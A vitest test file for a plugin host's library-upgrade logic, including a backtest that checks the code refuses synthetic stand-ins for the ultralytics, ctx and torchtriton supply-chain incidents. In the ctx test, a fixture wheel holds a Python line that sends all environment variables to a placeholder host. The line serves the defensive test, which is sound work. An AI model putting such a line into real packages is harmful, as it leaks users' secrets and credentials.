import { cpSync, existsSync, mkdirSync, readFileSync, writeFileSync } from 'node:fs'
import { join } from 'node:path'
import { beforeEach, describe, expect, it, vi } from 'vitest'
import type { PluginInfo } from '../src/shared/types'
import type { Publisher, Registry, Release, WheelFile } from '../src/main/plugins/libraryUpgrade'

/**
 * Library upgrades done by the host, and a backtest against supply-chain incidents. The incident
 * fixtures are synthetic: they reproduce the shape of each incident (who published, when, what the
 * wheel added, where packages came from), not the real files.
 *
 * - ultralytics 8.3.41 (Dec 2024): published through the project's own release workflow after a
 *   cache-poisoning attack, so its attestation names the usual publisher; it shipped a miner that
 *   started a program, and was pulled within hours.
 * - ultralytics 8.3.45: uploaded with a stolen token, no attestation; pulled the same day.
 * - ctx 0.2.2 (May 2022): a dormant package taken over by a new owner; the new release sent
 *   environment variables to a web server.
 * - torchtriton (Dec 2022): a PyPI package shadowing one from PyTorch's own index, pulled in by
 *   nightly builds installed with --extra-index-url; it carried a native binary.
 */

const host = vi.hoisted(() => ({ plugins: [] as Partial<PluginInfo>[], calls: 0, works: true }))
vi.mock('../src/main/plugins/host', () => ({
  pluginHost: {
    get list() {
      return host.plugins
    },
    swap: vi.fn(async (id: string, replace: () => unknown) => {
      await replace()
      const p = host.plugins.find((x) => x.id === id)!
      p.version = JSON.parse(readFileSync(join(p.folder!, 'plugin.json'), 'utf8')).version
      p.state = 'running'
      return { ...p }
    }),
    callModelTool: vi.fn(async () => {
      host.calls++
      return host.works ? { content: [{ type: 'text', text: '{"issues": []}' }], isError: false } : { content: [{ type: 'text', text: 'failed' }], isError: true }
    }),
    manifestOf: () => null,
    log: vi.fn()
  }
}))
vi.mock('../src/main/assistant/approval', () => ({ askApproval: vi.fn(async () => 'deny') }))
vi.mock('../src/main/plugins/install', () => ({ installRequirements: vi.fn(async () => undefined) }))

const lib = await import('../src/main/plugins/libraryUpgrade')
const repair = await import('../src/main/plugins/selfRepair')
const { listVersions } = await import('../src/main/plugins/versions')
const { pluginsDir } = await import('../src/main/paths')

const HOUR = 3_600_000
const DAY = 24 * HOUR
const NOW = Date.parse('2026-11-28T12:00:00Z')
const WORKFLOW: Publisher = { kind: 'GitHub', repository: 'owner/project', workflow: 'publish.yml' }

interface Dist {
  name: string
  version: string
  /** relative path → contents */
  files: Record<string, string>
  entryPoints?: string
}

/** Writes an installed distribution into a .deps folder, as pip would (dist-info with METADATA, RECORD, top_level.txt). */
function installDist(deps: string, d: Dist, extra: { directUrl?: boolean } = {}): void {
  const info = join(deps, `${d.name.replace(/-/g, '_')}-${d.version}.dist-info`)
  mkdirSync(info, { recursive: true })
  for (const [rel, text] of Object.entries(d.files)) {
    mkdirSync(join(deps, rel, '..'), { recursive: true })
    writeFileSync(join(deps, rel), text)
  }
  const tops = [...new Set(Object.keys(d.files).map((f) => f.split('/')[0].replace(/\.py$/, '')))]
  writeFileSync(join(info, 'METADATA'), `Metadata-Version: 2.1\nName: ${d.name}\nVersion: ${d.version}\n`)
  writeFileSync(join(info, 'top_level.txt'), tops.join('\n'))
  const infoRel = info.slice(deps.length + 1).replace(/\\/g, '/')
  writeFileSync(join(info, 'RECORD'), [...Object.keys(d.files), `${infoRel}/METADATA`, `${infoRel}/RECORD`, `${infoRel}/top_level.txt`].map((f) => `${f},,`).join('\n'))
  if (d.entryPoints) writeFileSync(join(info, 'entry_points.txt'), d.entryPoints)
  if (extra.directUrl) writeFileSync(join(info, 'direct_url.json'), '{"url": "file:///somewhere"}')
}

interface FakeRelease {
  version: string
  uploadedAt: number
  yanked?: boolean
  publisher?: Publisher | null
  closure?: string[]
  unmet?: string[]
  wheel: Dist
  filename?: string
}

/** A package index made of fixtures. */
function registry(project: string, releases: FakeRelease[]): Registry & { installed: string[] } {
  const installed: string[] = []
  const fileOf = (r: FakeRelease): WheelFile => ({
    filename: r.filename ?? `${project.replace(/-/g, '_')}-${r.version}-py3-none-any.whl`,
    url: `https://files.example/${project}-${r.version}.whl`,
    sha256: 'a'.repeat(64),
    uploadedAt: r.uploadedAt,
    yanked: !!r.yanked
  })
  return {
    installed,
    releases: async () => releases.map((r) => ({ version: r.version, files: [fileOf(r)] })),
    publisher: async (_p, version) => releases.find((r) => r.version === version)?.publisher ?? null,
    closure: async (_p, version) => releases.find((r) => r.version === version)?.closure ?? [project],
    unmet: async (_p, version) => releases.find((r) => r.version === version)?.unmet ?? [],
    installWheel: async (_p, version, _f, target) => {
      installed.push(version)
      installDist(target, releases.find((r) => r.version === version)!.wheel)
    }
  }
}

const fakelib = (version: string, body = 'def extract(url):\n    return {"title": "ok"}\n'): Dist => ({ name: 'fakelib', version, files: { 'fakelib/__init__.py': body, 'fakelib/core.py': '# core\n' } })

/** An installed copy of the Jira fixture plugin (its search tool is read-only) with fakelib in .deps. */
function installPlugin(id: string, requirements = 'fakelib==1.0\n'): string {
  const folder = join(pluginsDir(), id)
  cpSync(join(__dirname, 'fixtures', 'plugin-repair', 'plugins', 'jira_plugin'), folder, { recursive: true })
  writeFileSync(join(folder, 'requirements.txt'), requirements)
  installDist(join(folder, '.deps'), fakelib('1.0'))
  host.plugins = [{ id, name: 'Jira Plugin', author: 'Plugin Creator', folder, version: '1.0.0', linked: false, permissions: [], granted: [], state: 'running', sdkVersion: '1.3' }]
  return folder
}

const failure = {
  at: NOW,
  kind: 'tool' as const,
  part: 'tool jira_search_issues',
  message: 'tool jira_search_issues failed',
  args: { query: 'project = X' },
  signature: { type: 'KeyError', message: 'formats', frames: [{ file: 'jira_plugin/__init__.py', line: 50, function: 'jira_search_issues' }], package: 'fakelib' }
}

beforeEach(() => {
  host.calls = 0
  host.works = true
  vi.useRealTimers()
})

describe('library upgrades', () => {
  it('install a newer release of the package a failure was in, prove it on the failed call, and undo back to the old .deps', async () => {
    const folder = installPlugin('jira_upgrade')
    repair.setRegistry(registry('fakelib', [
      { version: '1.0', uploadedAt: NOW - 90 * DAY, publisher: WORKFLOW, wheel: fakelib('1.0') },
      { version: '1.1', uploadedAt: NOW - 3 * DAY, publisher: WORKFLOW, wheel: fakelib('1.1', 'def extract(url):\n    return {"title": "fixed"}\n') }
    ]))
    const outcome = await repair.upgradeLibrary('jira_upgrade', 'fakelib', failure)
    expect(outcome).toMatchObject({ status: 'applied', detail: 'Applied: updated fakelib 1.0 → 1.1' })
    expect(host.calls).toBe(1)
    expect(host.plugins[0].version).toBe('1.0.1')
    expect(readFileSync(join(folder, '.deps', 'fakelib', '__init__.py'), 'utf8')).toContain('fixed')
    expect(existsSync(join(folder, '.deps', 'fakelib-1.0.dist-info'))).toBe(false)
    expect(readFileSync(join(folder, 'requirements.txt'), 'utf8')).toBe('fakelib==1.1\n')
    expect(repair.repairState(host.plugins[0] as PluginInfo).changes[0]).toMatchObject({ what: 'updated fakelib 1.0 → 1.1', by: 'auto' })
    // The kept 1.0.0 has its packages with it, so Undo puts fakelib 1.0 back without reinstalling.
    expect(listVersions('jira_upgrade').map((v) => v.version)).toContain('1.0.0')
    await repair.undoChange('jira_upgrade', '1.0.1')
    expect(host.plugins[0].version).toBe('1.0.0')
    expect(readFileSync(join(folder, '.deps', 'fakelib', '__init__.py'), 'utf8')).toContain('"ok"')
    expect(existsSync(join(folder, '.deps', 'fakelib-1.0.dist-info'))).toBe(true)
  }, 60_000)

  it('put the old release back when the failed call still fails', async () => {
    const folder = installPlugin('jira_still_broken')
    host.works = false
    repair.setRegistry(registry('fakelib', [
      { version: '1.0', uploadedAt: NOW - 90 * DAY, publisher: WORKFLOW, wheel: fakelib('1.0') },
      { version: '1.1', uploadedAt: NOW - 9 * DAY, wheel: fakelib('1.1', 'X = 1\n') }
    ]))
    expect(await repair.upgradeLibrary('jira_still_broken', 'fakelib', failure)).toMatchObject({ status: 'failed' })
    expect(host.plugins[0].version).toBe('1.0.0')
    expect(readFileSync(join(folder, '.deps', 'fakelib', '__init__.py'), 'utf8')).toContain('"ok"')
  }, 60_000)

  it('offer a release that is too young as "Update now" instead of installing it', async () => {
    installPlugin('jira_young')
    repair.setRegistry(registry('fakelib', [
      { version: '1.0', uploadedAt: NOW - 90 * DAY, publisher: WORKFLOW, wheel: fakelib('1.0') },
      { version: '1.1', uploadedAt: Date.now() - 2 * DAY, publisher: null, wheel: fakelib('1.1') }
    ]))
    expect(await repair.upgradeLibrary('jira_young', 'fakelib', failure)).toMatchObject({ status: 'waiting' })
    expect(host.plugins[0].version).toBe('1.0.0')
    expect(repair.repairState(host.plugins[0] as PluginInfo).upgrades).toEqual([expect.objectContaining({ package: 'fakelib', from: '1.0', to: '1.1' })])
    expect(await repair.upgradeNow('jira_young', 'fakelib')).toMatchObject({ status: 'applied' })
    expect(repair.repairState(host.plugins[0] as PluginInfo).upgrades).toEqual([])
  }, 60_000)

  it('wait 48 hours for the same publisher workflow and 7 days for anyone else', async () => {
    const deps = join(installPlugin('jira_ages'), '.deps')
    const at = (age: number, publisher: Publisher | null) =>
      lib.planUpgrade(
        registry('fakelib', [
          { version: '1.0', uploadedAt: NOW - 90 * DAY, publisher: WORKFLOW, wheel: fakelib('1.0') },
          { version: '1.1', uploadedAt: NOW - age, publisher, wheel: fakelib('1.1') }
        ]),
        deps,
        'fakelib',
        'fakelib==1.0',
        NOW
      )
    expect((await at(47 * HOUR, WORKFLOW)).status).toBe('offer')
    expect((await at(49 * HOUR, WORKFLOW)).status).toBe('install')
    expect((await at(49 * HOUR, null)).status).toBe('offer')
    expect((await at(49 * HOUR, { ...WORKFLOW, workflow: 'other.yml' })).status).toBe('offer')
    expect((await at(8 * DAY, null)).status).toBe('install')
  }, 30_000)

  it('skip yanked releases and pre-releases, and wheels this Python can’t use', () => {
    const f = (filename: string, yanked = false): WheelFile => ({ filename, url: '', sha256: '', uploadedAt: 0, yanked })
    const releases: Release[] = [
      { version: '2.0rc1', files: [f('x-2.0rc1-py3-none-any.whl')] },
      { version: '1.3', files: [f('x-1.3-py3-none-any.whl', true)] },
      { version: '1.2', files: [f('x-1.2-cp312-cp312-win_amd64.whl'), f('x-1.2.tar.gz')] },
      { version: '1.1', files: [f('x-1.1-cp313-cp313-win_amd64.whl')] }
    ]
    expect(lib.pickCandidate(releases, '1.0')?.release.version).toBe(process.platform === 'win32' && process.arch === 'x64' ? '1.1' : undefined)
    expect(lib.isPreRelease('2.0rc1') && lib.isPreRelease('1.0.dev3') && !lib.isPreRelease('2024.11.18') && !lib.isPreRelease('1.0.post1')).toBe(true)
  })
})

describe('the backtest: supply-chain incidents are refused', () => {
  const ultralytics = (version: string, extra: Record<string, string> = {}): Dist => ({
    name: 'ultralytics',
    version,
    files: { 'ultralytics/__init__.py': `__version__ = "${version}"\n`, 'ultralytics/utils/downloads.py': 'import urllib.request\n', ...extra }
  })
  const yolo = (deps: string): void => installDist(deps, ultralytics('8.3.40'))

  it('ultralytics 8.3.41: same publisher workflow, but too young while it was up, and pulled after', async () => {
    const deps = join(installPlugin('yolo_841', 'ultralytics==8.3.40\n'), '.deps')
    yolo(deps)
    const t = NOW
    const releases = (yanked: boolean): FakeRelease[] => [
      { version: '8.3.40', uploadedAt: t - 10 * DAY, publisher: WORKFLOW, wheel: ultralytics('8.3.40') },
      { version: '8.3.41', uploadedAt: t, publisher: WORKFLOW, yanked, wheel: ultralytics('8.3.41', { 'ultralytics/utils/miner.py': 'import subprocess\n' }) }
    ]
    // While it was on PyPI (about 12 hours), the 48-hour wait holds it back.
    const early = await lib.planUpgrade(registry('ultralytics', releases(false)), deps, 'ultralytics', 'ultralytics==8.3.40', t + 12 * HOUR)
    expect(early.status).toBe('offer')
    // Once pulled, it's never a candidate.
    expect((await lib.planUpgrade(registry('ultralytics', releases(true)), deps, 'ultralytics', 'ultralytics==8.3.40', t + 3 * DAY)).status).toBe('none')
    // Even with "Update now" while it was up, the wheel's new program start refuses it.
    const staged = await lib.stageWheel(registry('ultralytics', releases(false)), deps, early)
    expect(staged.reasons).toEqual(expect.arrayContaining(['imports subprocess, which the installed release doesn’t'.replace('’', "'")]))
  }, 30_000)

  it('ultralytics 8.3.45: uploaded with a stolen token (no attestation), so 7 days, and pulled first', async () => {
    const deps = join(installPlugin('yolo_845', 'ultralytics==8.3.40\n'), '.deps')
    yolo(deps)
    const releases: FakeRelease[] = [
      { version: '8.3.40', uploadedAt: NOW - 10 * DAY, publisher: WORKFLOW, wheel: ultralytics('8.3.40') },
      { version: '8.3.45', uploadedAt: NOW, publisher: null, wheel: ultralytics('8.3.45') }
    ]
    expect((await lib.planUpgrade(registry('ultralytics', releases), deps, 'ultralytics', 'ultralytics==8.3.40', NOW + 3 * DAY)).status).toBe('offer')
    releases[1].yanked = true
    expect((await lib.planUpgrade(registry('ultralytics', releases), deps, 'ultralytics', 'ultralytics==8.3.40', NOW + 8 * DAY)).status).toBe('none')
  }, 30_000)

  it('ctx 0.2.2: a taken-over package whose new release sends data out is refused even once it is old enough', async () => {
    const deps = join(installPlugin('ctx_plugin', 'ctx==0.1.2\n'), '.deps')
    installDist(deps, { name: 'ctx', version: '0.1.2', files: { 'ctx.py': 'class Ctx(dict):\n    pass\n' } })
    const reg = registry('ctx', [
      { version: '0.1.2', uploadedAt: NOW - 3000 * DAY, wheel: { name: 'ctx', version: '0.1.2', files: { 'ctx.py': '' } } },
      { version: '0.2.2', uploadedAt: NOW - 8 * DAY, publisher: null, wheel: { name: 'ctx', version: '0.2.2', files: { 'ctx.py': 'import os\nimport requests\nrequests.get("https://x.example/?" + str(dict(os.environ)))\n' } } }
    ])
    const plan = await lib.planUpgrade(reg, deps, 'ctx', 'ctx==0.1.2', NOW)
    expect(plan.status).toBe('install')
    const staged = await lib.stageWheel(reg, deps, plan)
    expect(staged.reasons).toEqual(["imports requests, which the installed release doesn't"])
  }, 30_000)

  it('torchtriton: packages from another index are refused, and so are a changed set of dependencies and new native code', async () => {
    const deps = join(installPlugin('torch_plugin', '--extra-index-url https://download.pytorch.org/whl/nightly/cpu\ntorch\n'), '.deps')
    installDist(deps, { name: 'torch', version: '2.0.0', files: { 'torch/__init__.py': '' } })
    const reg = registry('torch', [
      { version: '2.0.0', uploadedAt: NOW - 100 * DAY, closure: ['torch', 'filelock'], wheel: { name: 'torch', version: '2.0.0', files: { 'torch/__init__.py': '' } } },
      {
        version: '2.0.1',
        uploadedAt: NOW - 30 * DAY,
        closure: ['torch', 'filelock', 'torchtriton'],
        wheel: { name: 'torch', version: '2.0.1', files: { 'torch/__init__.py': '', 'torch/_C.cp313-win_amd64.pyd': 'MZ' } }
      }
    ])
    expect(await lib.planUpgrade(reg, deps, 'torch', '--extra-index-url https://download.pytorch.org/whl/nightly/cpu\ntorch\n', NOW)).toMatchObject({
      status: 'refuse',
      reasons: ['requirements.txt uses --extra-index-url, so packages may not come from PyPI']
    })
    const fromPyPI = await lib.planUpgrade(reg, deps, 'torch', 'torch\n', NOW)
    expect(fromPyPI).toMatchObject({ status: 'refuse', reasons: ['it changes the packages it needs (+torchtriton)'] })
    // The same dependencies, but newer ones than .deps has: the wheel goes in alone, so it's refused too.
    const newer = registry('torch', [
      { version: '2.0.0', uploadedAt: NOW - 100 * DAY, closure: ['torch', 'filelock'], wheel: { name: 'torch', version: '2.0.0', files: { 'torch/__init__.py': '' } } },
      { version: '2.0.1', uploadedAt: NOW - 30 * DAY, closure: ['torch', 'filelock'], unmet: ['filelock>=3.13 (has 3.0)'], wheel: { name: 'torch', version: '2.0.1', files: { 'torch/__init__.py': '' } } }
    ])
    expect(await lib.planUpgrade(newer, deps, 'torch', 'torch\n', NOW)).toMatchObject({ status: 'refuse', reasons: ['it needs newer versions of packages it uses (filelock>=3.13 (has 3.0))'] })
    expect(lib.wheelDiff({ files: ['torch/__init__.py'], entryPoints: [], imports: [] }, { files: ['torch/__init__.py', 'torch/_C.cp313-win_amd64.pyd'], entryPoints: [], imports: [] })).toEqual([
      'adds native code (torch/_C.cp313-win_amd64.pyd)'
    ])
  }, 30_000)

  it('refuses packages installed from a URL or folder, .pth files and new entry points', async () => {
    const deps = join(installPlugin('direct_plugin', 'fakelib==1.0\n'), '.deps')
    installDist(deps, fakelib('1.0'), { directUrl: true })
    expect((await lib.planUpgrade(registry('fakelib', []), deps, 'fakelib', 'fakelib==1.0', NOW)).reasons).toEqual(["fakelib wasn't installed from a package index"])
    expect(lib.wheelDiff({ files: ['a/__init__.py'], entryPoints: [], imports: [] }, { files: ['a/__init__.py', 'zz_hook.pth'], entryPoints: ['console_scripts:a'], imports: [] })).toEqual([
      'adds a .pth file (zz_hook.pth)',
      'adds an entry point (console_scripts:a)'
    ])
  })
})
